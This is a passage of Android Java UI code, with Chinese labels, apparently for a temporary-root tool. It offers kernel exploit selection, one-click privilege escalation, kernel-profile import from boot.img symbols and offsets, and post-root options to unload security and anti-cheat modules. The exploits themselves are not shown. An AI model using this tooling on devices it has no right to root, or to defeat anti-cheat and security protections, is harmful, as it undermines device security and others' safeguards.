        /* ---------- status card ---------- */
        LinearLayout statusCard = card();
        LinearLayout.LayoutParams scLp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        scLp.topMargin = dp(18);
        content.addView(statusCard, scLp);

        LinearLayout statusTop = new LinearLayout(this);
        statusTop.setOrientation(LinearLayout.HORIZONTAL);
        statusTop.setGravity(Gravity.CENTER_VERTICAL);
        TextView section = label("运行状态", 11f, MUTED);
        section.setLetterSpacing(0.12f);
        statusTop.addView(section, new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.WRAP_CONTENT, 1f));
        statusChip = chip();
        setChip(statusChip, "待检查", CHIP_BLUE);
        statusTop.addView(statusChip);
        statusCard.addView(statusTop);

        TextView kernelLabel = label("当前内核", 10.5f, 0xFF6F8AA3);
        LinearLayout.LayoutParams klp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        klp.topMargin = dp(14);
        statusCard.addView(kernelLabel, klp);

        kernelText = label(release, 11.5f, 0xFFD7E8F7);
        kernelText.setTypeface(Typeface.create("monospace", Typeface.NORMAL));
        kernelText.setLineSpacing(dp(2), 1f);
        kernelText.setTextIsSelectable(true);
        LinearLayout.LayoutParams ktlp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        ktlp.topMargin = dp(4);
        statusCard.addView(kernelText, ktlp);

        kernelNote = label("", 10.5f, 0xFFFBBF24);
        LinearLayout.LayoutParams knlp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        knlp.topMargin = dp(4);
        kernelNote.setVisibility(View.GONE);
        statusCard.addView(kernelNote, knlp);

        engineText = label("", 11.5f, MUTED);
        LinearLayout.LayoutParams etlp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        etlp.topMargin = dp(8);
        statusCard.addView(engineText, etlp);
        refreshEngineText();

        vulnText = label("", 11f, 0xFF9BC7DE);
        LinearLayout.LayoutParams vtlp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        vtlp.topMargin = dp(6);
        statusCard.addView(vulnText, vtlp);

        deviceText = label(Build.MANUFACTURER + " " + Build.MODEL + "  ·  "
                + Build.DEVICE + "  ·  " + Build.PRODUCT, 10.5f, 0xFF6F8AA3);
        LinearLayout.LayoutParams dtlp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        dtlp.topMargin = dp(5);
        statusCard.addView(deviceText, dtlp);

        View divider = new View(this);
        divider.setBackgroundColor(0x1AFFFFFF);
        LinearLayout.LayoutParams dlp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, dp(1));
        dlp.topMargin = dp(14);
        dlp.bottomMargin = dp(12);
        statusCard.addView(divider, dlp);

        LinearLayout chips = new LinearLayout(this);
        chips.setOrientation(LinearLayout.HORIZONTAL);
        shizukuChip = chip();
        shizukuChip.setText("Shizuku 待检查");
        setChip(shizukuChip, "Shizuku 待检查", CHIP_GRAY);
        LinearLayout.LayoutParams clp = new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.WRAP_CONTENT, 1f);
        chips.addView(shizukuChip, clp);
        managerChip = chip();
        setChip(managerChip, "管理器待检查", CHIP_GRAY);
        LinearLayout.LayoutParams mlp = new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.WRAP_CONTENT, 1f);
        mlp.leftMargin = dp(8);
        chips.addView(managerChip, mlp);
        statusCard.addView(chips);

        managerSelector = label("", 10.5f, BLUE);
        managerSelector.setGravity(Gravity.CENTER_VERTICAL);
        managerSelector.setPadding(dp(12), dp(8), dp(12), dp(8));
        managerSelector.setBackground(roundedStroke(0xFF123347, 100, 0xFF1E5A6B));
        managerSelector.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) { showManagerDialog(); }
        });
        LinearLayout.LayoutParams mslp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        mslp.topMargin = dp(10);
        statusCard.addView(managerSelector, mslp);
        updateManagerUi();

        /* ---------- actions ---------- */
        LinearLayout actionCard = card();
        LinearLayout.LayoutParams aclp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        aclp.topMargin = dp(14);
        content.addView(actionCard, aclp);

        TextView actionTitle = label("提权操作", 11f, MUTED);
        actionTitle.setLetterSpacing(0.12f);
        actionCard.addView(actionTitle);

        TextView exploitLabel = label("内核漏洞", 11f, MUTED);
        exploitLabel.setLetterSpacing(0.12f);
        LinearLayout.LayoutParams ellp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        ellp.topMargin = dp(14);
        actionCard.addView(exploitLabel, ellp);

        exploitRow = new LinearLayout(this);
        exploitRow.setOrientation(LinearLayout.VERTICAL);
        LinearLayout.LayoutParams erlp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        erlp.topMargin = dp(8);
        actionCard.addView(exploitRow, erlp);

        exploitHint = label("", 10.5f, 0xFF7F9CB4);
        LinearLayout.LayoutParams ehlp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        ehlp.topMargin = dp(8);
        actionCard.addView(exploitHint, ehlp);
        refreshExploitUi();

        LinearLayout secondaryRow = new LinearLayout(this);
        secondaryRow.setOrientation(LinearLayout.HORIZONTAL);
        LinearLayout.LayoutParams srlp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        srlp.topMargin = dp(12);
        actionCard.addView(secondaryRow, srlp);

        checkBtn = pillButton("检查状态", false);
        checkBtn.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) { refreshShizuku(true); }
        });
        LinearLayout.LayoutParams cblp = new LinearLayout.LayoutParams(0, dp(44), 1f);
        cblp.rightMargin = dp(6);
        secondaryRow.addView(checkBtn, cblp);

        permBtn = pillButton("请求授权", false);
        permBtn.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) { requestPermission(); }
        });
        LinearLayout.LayoutParams pblp = new LinearLayout.LayoutParams(0, dp(44), 1f);
        pblp.leftMargin = dp(6);
        secondaryRow.addView(permBtn, pblp);

        Button wadbBtn = pillButton("无线调试", false);
        wadbBtn.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) { startWirelessDebugFlow(); }
        });
        wadbBtn.setOnLongClickListener(new View.OnLongClickListener() {
            @Override public boolean onLongClick(View v) {
                showWirelessDialog();
                return true;
            }
        });
        LinearLayout.LayoutParams wlp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, dp(44));
        wlp.topMargin = dp(8);
        actionCard.addView(wadbBtn, wlp);

        runBtn = pillButton("一键提权", true);
        runBtn.setTextSize(16f);
        runBtn.setTypeface(Typeface.create("sans-serif", Typeface.BOLD));
        runBtn.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) { startRun(); }
        });
        LinearLayout.LayoutParams rblp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, dp(54));
        rblp.topMargin = dp(12);
        actionCard.addView(runBtn, rblp);

        TextView hint = label("需要 Root 管理器；143204 直接应用内执行，其余漏洞需要 Shizuku / 无线 ADB 授权；建议冷启动后只执行一次。", 10.5f, 0xFF6F8AA3);
        LinearLayout.LayoutParams hlp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        hlp.topMargin = dp(10);
        actionCard.addView(hint, hlp);

        sameBoot = new CheckBox(this);
        sameBoot.setText("允许同一开机重复执行（高风险）");
        sameBoot.setTextSize(10.5f);
        sameBoot.setTextColor(MUTED);
        sameBoot.setButtonTintList(new ColorStateList(
                new int[][]{new int[]{android.R.attr.state_checked}, new int[]{}},
                new int[]{ACCENT, 0xFF5F7C95}));
        LinearLayout.LayoutParams sblp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        sblp.topMargin = dp(8);
        actionCard.addView(sameBoot, sblp);

        allowShell = new CheckBox(this);
        allowShell.setText("提权后放行 shell 获取 root（allow_shell）");
        allowShell.setTextSize(10.5f);
        allowShell.setTextColor(MUTED);
        allowShell.setChecked(prefs.getBoolean("allow_shell", true));
        allowShell.setButtonTintList(new ColorStateList(
                new int[][]{new int[]{android.R.attr.state_checked}, new int[]{}},
                new int[]{ACCENT, 0xFF5F7C95}));
        allowShell.setOnCheckedChangeListener(new CompoundButton.OnCheckedChangeListener() {
            @Override public void onCheckedChanged(CompoundButton buttonView, boolean isChecked) {
                prefs.edit().putBoolean("allow_shell", isChecked).apply();
            }
        });
        LinearLayout.LayoutParams aslp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        aslp.topMargin = dp(2);
        actionCard.addView(allowShell, aslp);

        autoDisableDevopts = new CheckBox(this);
        autoDisableDevopts.setText("提权成功后自动关闭开发者选项");
        autoDisableDevopts.setTextSize(10.5f);
        autoDisableDevopts.setTextColor(MUTED);
        autoDisableDevopts.setChecked(prefs.getBoolean("auto_disable_devopts", false));
        autoDisableDevopts.setButtonTintList(new ColorStateList(
                new int[][]{new int[]{android.R.attr.state_checked}, new int[]{}},
                new int[]{ACCENT, 0xFF5F7C95}));
        autoDisableDevopts.setOnCheckedChangeListener(new CompoundButton.OnCheckedChangeListener() {
            @Override public void onCheckedChanged(CompoundButton buttonView, boolean isChecked) {
                prefs.edit().putBoolean("auto_disable_devopts", isChecked).apply();
            }
        });
        LinearLayout.LayoutParams adlp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        adlp.topMargin = dp(2);
        actionCard.addView(autoDisableDevopts, adlp);

        /* 越狱后处理：禁用安全弹窗 / 卸载安全守护 / 卸载反作弊 */
        addOptionCheck(actionCard, "提权成功后禁用安全弹窗", "post_antiroot", false);
        addOptionCheck(actionCard, "提权成功后卸载安全守护模块", "post_unload", false);
        addOptionCheck(actionCard, "提权成功后卸载反作弊模块", "post_anticheat", false);
        addOptionCheck(actionCard, "提权成功后软重启", "post_reboot", false);

        /* ---------- log ---------- */
        LinearLayout logCard = card();
        LinearLayout.LayoutParams lclp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        lclp.topMargin = dp(14);
        content.addView(logCard, lclp);

        LinearLayout logHead = new LinearLayout(this);
        logHead.setOrientation(LinearLayout.HORIZONTAL);
        logHead.setGravity(Gravity.CENTER_VERTICAL);
        TextView logTitle = label("运行日志", 11f, MUTED);
        logTitle.setLetterSpacing(0.12f);
        logHead.addView(logTitle, new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.WRAP_CONTENT, 1f));
        busy = new ProgressBar(this, null, android.R.attr.progressBarStyleSmall);
        busy.setIndeterminateTintList(ColorStateList.valueOf(ACCENT));
        busy.setVisibility(View.GONE);
        logHead.addView(busy, new LinearLayout.LayoutParams(dp(18), dp(18)));
        TextView export = label("导出日志", 11f, 0xFF93C5FD);
        export.setPadding(dp(10), dp(4), dp(8), dp(4));
        export.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) { exportRunLogs(); }
        });
        logHead.addView(export);
        TextView clear = label("清空", 11f, ACCENT);
        clear.setPadding(dp(10), dp(4), 0, dp(4));
        clear.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) {
                log.setLength(0);
                try { new File(getFilesDir(), "last-run.log").delete(); } catch (Throwable ignored) {}
                append("日志已清空。");
            }
        });
        logHead.addView(clear);
        logCard.addView(logHead);

        logScroll = new ScrollView(this);
        logScroll.setBackground(roundedStroke(0xFF08131F, 12, 0xFF172C3F));
        logScroll.setPadding(dp(12), dp(10), dp(12), dp(10));
        logScroll.setVerticalScrollBarEnabled(true);
        logScroll.setOverScrollMode(View.OVER_SCROLL_NEVER);
        /* The console lives inside the page ScrollView; without this the outer
         * container steals the gesture and the log can never be scrolled. */
        logScroll.setOnTouchListener(new View.OnTouchListener() {
            @Override public boolean onTouch(View v, MotionEvent e) {
                switch (e.getActionMasked()) {
                    case MotionEvent.ACTION_DOWN:
                        /* Reading history: stop yanking the view back to the end. */
                        logAutoScroll = false;
                        v.getParent().requestDisallowInterceptTouchEvent(true);
                        break;
                    case MotionEvent.ACTION_MOVE:
                        v.getParent().requestDisallowInterceptTouchEvent(true);
                        break;
                    case MotionEvent.ACTION_UP:
                    case MotionEvent.ACTION_CANCEL:
                        v.getParent().requestDisallowInterceptTouchEvent(false);
                        View child = ((ScrollView) v).getChildAt(0);
                        int max = child == null ? 0 : Math.max(0, child.getHeight() - v.getHeight());
                        if (v.getScrollY() >= max - dp(16)) logAutoScroll = true;
                        break;
                }
                return false;
            }
        });
        logView = new TextView(this);
        logView.setTypeface(Typeface.create("monospace", Typeface.NORMAL));
        logView.setTextSize(10.5f);
        logView.setTextColor(0xFFB9D5E8);
        logView.setLineSpacing(dp(2), 1f);
        logView.setText("等待操作…");
        logScroll.addView(logView);
        LinearLayout.LayoutParams lglp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, dp(230));
        lglp.topMargin = dp(10);
        logCard.addView(logScroll, lglp);

        TextView footer = label("仅用于自有设备 · 临时 root，重启后失效", 10f, 0xFF5F7C95);
        footer.setGravity(Gravity.CENTER);
        LinearLayout.LayoutParams flp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        flp.topMargin = dp(18);
        content.addView(footer, flp);

        return root;
    }

    /* ---------------- bottom tab bar + about page ---------------- */

    /* 底部导航：按 COUI 17 FloatingNavigationBar 规范（56dp 悬浮胶囊、
     * 24dp 图标 + 10dp 标签、项目 48dp 高 / 最大 70dp 宽 / 间距 8dp、
     * 胶囊内边距 12dp、胶囊外最小边距 16dp），配色沿用本 App 主题。 */
    private View buildRoot() {
        FrameLayout root = new FrameLayout(this);
        root.setBackground(new GradientDrawable(
                GradientDrawable.Orientation.TL_BR,
                new int[]{BG0, BG1, 0xFF081521}));
        pageHost = new FrameLayout(this);
        root.addView(pageHost, new FrameLayout.LayoutParams(
                FrameLayout.LayoutParams.MATCH_PARENT,
                FrameLayout.LayoutParams.MATCH_PARENT));

        View scrim = new View(this);
        scrim.setBackground(new GradientDrawable(
                GradientDrawable.Orientation.BOTTOM_TOP,
                new int[]{0xF2081521, 0x00081521}));
        FrameLayout.LayoutParams scLp = new FrameLayout.LayoutParams(
                FrameLayout.LayoutParams.MATCH_PARENT, dp(118), Gravity.BOTTOM);
        root.addView(scrim, scLp);

        tabBar = new LinearLayout(this);
        tabBar.setOrientation(LinearLayout.HORIZONTAL);
        tabBar.setGravity(Gravity.CENTER_VERTICAL);
        tabBar.setBackground(roundedStroke(0xF20C1F30, 28, 0xFF1E3A52));
        tabBar.setPadding(dp(12), 0, dp(12), 0);
        tabHome = buildTabItem("提权", 0, 0);
        tabSettings = buildTabItem("设置", 1, 2);
        tabAbout = buildTabItem("关于", 2, 1);
        /* 点击区撑满整条 tabBar（56dp 高），别只留 48dp 让上下 4dp 点不到 */
        int tabH = LinearLayout.LayoutParams.MATCH_PARENT;
        tabBar.addView(tabHome, new LinearLayout.LayoutParams(dp(74), tabH));
        LinearLayout.LayoutParams stlp = new LinearLayout.LayoutParams(dp(74), tabH);
        stlp.leftMargin = dp(6);
        tabBar.addView(tabSettings, stlp);
        LinearLayout.LayoutParams alp = new LinearLayout.LayoutParams(dp(74), tabH);
        alp.leftMargin = dp(6);
        tabBar.addView(tabAbout, alp);

        FrameLayout.LayoutParams blp = new FrameLayout.LayoutParams(
                FrameLayout.LayoutParams.WRAP_CONTENT, dp(56),
                Gravity.BOTTOM | Gravity.CENTER_HORIZONTAL);
        blp.bottomMargin = dp(16) + systemBars()[1];
        root.addView(tabBar, blp);
        selectTab(0);
        return root;
    }

    private LinearLayout buildTabItem(final String text, final int idx,
                                      final int iconKind) {
        LinearLayout item = new LinearLayout(this);
        item.setOrientation(LinearLayout.VERTICAL);
        item.setGravity(Gravity.CENTER_HORIZONTAL | Gravity.CENTER_VERTICAL);
        TabIconView icon = new TabIconView(this, iconKind);
        item.addView(icon, new LinearLayout.LayoutParams(dp(24), dp(24)));
        TextView lbl = label(text, 10f, MUTED);
        lbl.setTextSize(android.util.TypedValue.COMPLEX_UNIT_PX, dp(10));
        lbl.setGravity(Gravity.CENTER);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        lp.topMargin = dp(2);
        item.addView(lbl, lp);
        item.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) { selectTab(idx); }
        });
        return item;
    }

    private void styleTab(LinearLayout item, boolean on) {
        if (item == null) return;
        /* 选中态只变颜色（参考图），不再画胶囊底。 */
        for (int i = 0; i < item.getChildCount(); i++) {
            View c = item.getChildAt(i);
            if (c instanceof TabIconView) ((TabIconView) c).setTint(on ? ACCENT : MUTED);
            else if (c instanceof TextView) ((TextView) c).setTextColor(on ? ACCENT : MUTED);
        }
    }

    private void selectTab(int idx) {
        if (pageHost == null) return;
        if (idx == 2 && aboutPage == null) aboutPage = buildAbout();
        pageHost.removeAllViews();
        View v;
        if (idx == 1) v = buildKernelProfile();
        else if (idx == 2) v = aboutPage;
        else v = homePage;
        pageHost.addView(v, new FrameLayout.LayoutParams(
                FrameLayout.LayoutParams.MATCH_PARENT,
                FrameLayout.LayoutParams.MATCH_PARENT));
        styleTab(tabHome, idx == 0);
        styleTab(tabSettings, idx == 1);
        styleTab(tabAbout, idx == 2);
    }

    private void openDisclaimer() {
        if (pageHost == null) return;
        if (disclaimerPage == null) disclaimerPage = buildDisclaimer();
        pageHost.removeAllViews();
        pageHost.addView(disclaimerPage, new FrameLayout.LayoutParams(
                FrameLayout.LayoutParams.MATCH_PARENT,
                FrameLayout.LayoutParams.MATCH_PARENT));
    }

    /* ================= 内核 Profile · 导入 / 导出 ================= */

    private static final int REQ_KP_IMG = 1003;
    private static final int REQ_KP_JSON = 1004;
    private View kernelProfilePage;
    private LinearLayout kpListBox;
    private TextView kpCurText, kpHitText;
    private String kpSelected = null;
    private TextView kernelNote, vulnText;

    private File kpStoreDir() {
        File d = new File(getFilesDir(), "kprofiles");
        if (!d.exists()) d.mkdirs();
        return d;
    }

    private java.util.List<File> kpImported() {
        java.util.List<File> l = new java.util.ArrayList<File>();
        File[] fs = kpStoreDir().listFiles();
        if (fs != null) {
            for (File f : fs) if (f.isFile()) l.add(f);
        }
        java.util.Collections.sort(l, new java.util.Comparator<File>() {
            @Override public int compare(File a, File b) {
                return a.getName().compareTo(b.getName());
            }
        });
        return l;
    }

    private static String kpReleaseOfName(String n) {
        int i = n.indexOf('.');
        return i > 0 ? n.substring(0, i) : n;
    }

    /** 完整内核 release 从文件内容里读（文件名里的 release 带点，不能按第一个点切）。 */
    private String kpReleaseOf(File f) {
        String txt = readTextFile(f);
        if (txt != null) {
            for (String line : txt.split("\n")) {
                if (line.startsWith("release=")) return line.substring(8).trim();
            }
            int ri = txt.indexOf("\"release\"");
            if (ri >= 0) {
                int c = txt.indexOf(':', ri);
                if (c > 0) {
                    int q1 = txt.indexOf('"', c + 1);
                    int q2 = q1 >= 0 ? txt.indexOf('"', q1 + 1) : -1;
                    if (q1 > 0 && q2 > q1) return txt.substring(q1 + 1, q2).trim();
                }
            }
        }
        return kpReleaseOfName(f.getName());
    }

    private String kpNameOf(File f) {
        String txt = readTextFile(f);
        if (txt == null) return "";
        for (String line : txt.split("\n")) {
            if (line.startsWith("name=")) return line.substring(5).trim();
            if (line.startsWith("# Target:")) { }
        }
        int ri = txt.indexOf("\"label\"");
        if (ri >= 0) {
            int c = txt.indexOf(':', ri);
            if (c > 0) {
                int q1 = txt.indexOf('"', c + 1);
                int q2 = q1 >= 0 ? txt.indexOf('"', q1 + 1) : -1;
                if (q1 > 0 && q2 > q1) return txt.substring(q1 + 1, q2).trim();
            }
        }
        return "";
    }

    private static String kpKindOfName(String n) {
        if (n.endsWith(".timer.kv")) return "Timer";
        if (n.endsWith(".99491.json")) return "99491";
        if (n.endsWith(".143204.json")) return "143204";
        if (n.endsWith(".97935.profile")) return "97935";
        return "?";
    }

    private String readTextFile(File f) {
        try {
            FileInputStream in = new FileInputStream(f);
            byte[] b = new byte[(int) f.length()];
            int n = 0;
            while (n < b.length) {
                int r = in.read(b, n, b.length - n);
                if (r <= 0) break;
                n += r;
            }
            in.close();
            return new String(b, 0, n, "UTF-8");
        } catch (Throwable t) {
            return null;
        }
    }

    private boolean kpBuiltinMatch(String rel) {
        for (String[] row : MAP) { if (row[0].equals(rel)) return true; }
        return false;
    }

    private void openKernelProfile() {
        selectTab(1);
    }

    private View buildKernelProfile() {
        final String ver;
        String v = "?";
        try {
            PackageInfo pi = getPackageManager().getPackageInfo(getPackageName(), 0);
            v = pi.versionName;
        } catch (Throwable ignored) {}
        ver = v;

        ScrollView root = new ScrollView(this);
        root.setFillViewport(true);
        root.setOverScrollMode(View.OVER_SCROLL_NEVER);
        root.setBackground(new GradientDrawable(
                GradientDrawable.Orientation.TL_BR, new int[]{BG0, BG1, 0xFF081521}));

        LinearLayout content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        content.setPadding(dp(18), dp(22) + systemBars()[0], dp(18), dp(104));
        root.addView(content, new ScrollView.LayoutParams(
                ScrollView.LayoutParams.MATCH_PARENT, ScrollView.LayoutParams.WRAP_CONTENT));

        TextView title = label("设置", 20f, TEXT);
        title.setTypeface(Typeface.create("sans-serif", Typeface.BOLD));
        content.addView(title);
        TextView hsub = label("内核 Profile · 导入 / 导出 / 管理器", 11f, MUTED);
        LinearLayout.LayoutParams hslp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        hslp.topMargin = dp(6);
        content.addView(hsub, hslp);

        /* ---- 卡片 1：目标内核 Profile ---- */
        LinearLayout c1 = card();
        LinearLayout.LayoutParams c1lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        c1lp.topMargin = dp(16);
        content.addView(c1, c1lp);
        c1.addView(label("目标内核 Profile", 15f, TEXT));
        kpCurText = label("", 12.5f, 0xFFD7E8F7);
        LinearLayout.LayoutParams kclp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        kclp.topMargin = dp(10);
        c1.addView(kpCurText, kclp);
        TextView devLab = label("设备内核：", 10.5f, 0xFF6F8AA3);
        LinearLayout.LayoutParams dvlp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        dvlp.topMargin = dp(10);
        c1.addView(devLab, dvlp);
        TextView devVal = label(release, 11.5f, 0xFFD7E8F7);
        devVal.setTypeface(Typeface.create("monospace", Typeface.NORMAL));
        devVal.setTextIsSelectable(true);
        LinearLayout.LayoutParams dvvp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        dvvp.topMargin = dp(4);
        c1.addView(devVal, dvvp);
        kpHitText = label("", 12f, MUTED);
        LinearLayout.LayoutParams khtlp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        khtlp.topMargin = dp(8);
        c1.addView(kpHitText, khtlp);

        LinearLayout btnRow = new LinearLayout(this);
        btnRow.setOrientation(LinearLayout.HORIZONTAL);
        LinearLayout.LayoutParams brlp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        brlp.topMargin = dp(12);
        c1.addView(btnRow, brlp);
        Button selBtn = kpButton("选择内核", true);
        selBtn.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) { showSelectKernelDialog(); }
        });
        LinearLayout.LayoutParams sblp = new LinearLayout.LayoutParams(0, dp(52), 1f);
        sblp.rightMargin = dp(10);
        btnRow.addView(selBtn, sblp);
        Button expBtn = kpButton("导出当前 Profile", false);
        expBtn.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) { exportKernelProfile(ver); }
        });
        btnRow.addView(expBtn, new LinearLayout.LayoutParams(0, dp(52), 1.4f));
        TextView expTip = label("导出的文件名自动带版本号（如 …-v" + ver + ".kv）", 10.5f, 0xFF6F8AA3);
        LinearLayout.LayoutParams etlp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        etlp.topMargin = dp(8);
        c1.addView(expTip, etlp);

        /* ---- 卡片 2：导入内核文件 ---- */
        LinearLayout c2 = card();
        LinearLayout.LayoutParams c2lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        c2lp.topMargin = dp(14);
        content.addView(c2, c2lp);
        c2.addView(label("导入内核文件", 15f, TEXT));
        TextView impDesc = label("支持 boot.img（自动提取 BTF 结构偏移 + kallsyms 符号地址，"
                + "生成 98260 Timer 的 profile）与 JSON / profile 文本（CVE-2026-143204 / 97935）。"
                + "导入后同一内核的 Timer 选项会自动使用导入的 profile。", 11.5f, MUTED);
        impDesc.setLineSpacing(dp(3), 1f);
        LinearLayout.LayoutParams idlp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        idlp.topMargin = dp(8);
        c2.addView(impDesc, idlp);

        Button imgBtn = kpButton("导入 IMG（boot.img）", true);
        LinearLayout.LayoutParams iblp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, dp(52));
        iblp.topMargin = dp(12);
        c2.addView(imgBtn, iblp);
        imgBtn.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) { pickKernelFile(REQ_KP_IMG); }
        });
        Button otaBtn = kpButton("从 OTA 链接推导", false);
        LinearLayout.LayoutParams oblp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, dp(52));
        oblp.topMargin = dp(10);
        c2.addView(otaBtn, oblp);
        otaBtn.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) { showOtaDialog(); }
        });
        Button jsonBtn = kpButton("导入 JSON / Profile 文本", false);
        LinearLayout.LayoutParams jblp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, dp(52));
        jblp.topMargin = dp(10);
        c2.addView(jsonBtn, jblp);
        jsonBtn.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) { pickKernelFile(REQ_KP_JSON); }
        });

        /* ---- 卡片 3：已导入 Profile ---- */
        LinearLayout c3 = card();
        LinearLayout.LayoutParams c3lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        c3lp.topMargin = dp(14);
        content.addView(c3, c3lp);
        java.util.List<File> imps = kpImported();
        c3.addView(label("已导入 Profile（" + imps.size() + "）", 15f, TEXT));
        kpListBox = new LinearLayout(this);
        kpListBox.setOrientation(LinearLayout.VERTICAL);
        LinearLayout.LayoutParams lblp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        lblp.topMargin = dp(8);
        c3.addView(kpListBox, lblp);
        if (imps.isEmpty()) {
            kpListBox.addView(label("暂无", 12f, MUTED));
        } else {
            for (final File f : imps) {
                LinearLayout row = new LinearLayout(this);
                row.setOrientation(LinearLayout.HORIZONTAL);
                row.setGravity(Gravity.CENTER_VERTICAL);
                LinearLayout.LayoutParams rlp = new LinearLayout.LayoutParams(
                        LinearLayout.LayoutParams.MATCH_PARENT,
                        LinearLayout.LayoutParams.WRAP_CONTENT);
                rlp.topMargin = dp(8);
                kpListBox.addView(row, rlp);
                LinearLayout rt = new LinearLayout(this);
                rt.setOrientation(LinearLayout.VERTICAL);
                row.addView(rt, new LinearLayout.LayoutParams(0,
                        LinearLayout.LayoutParams.WRAP_CONTENT, 1f));
                TextView rn = label(kpReleaseOf(f), 10.5f, 0xFFD7E8F7);
                rn.setTypeface(Typeface.create("monospace", Typeface.NORMAL));
                rt.addView(rn);
                String kn = kpNameOf(f);
                TextView rk = label(kpKindOfName(f.getName()) + " · " + f.length() + " B"
                        + (kn.isEmpty() ? "" : " · " + kn), 10.5f, MUTED);
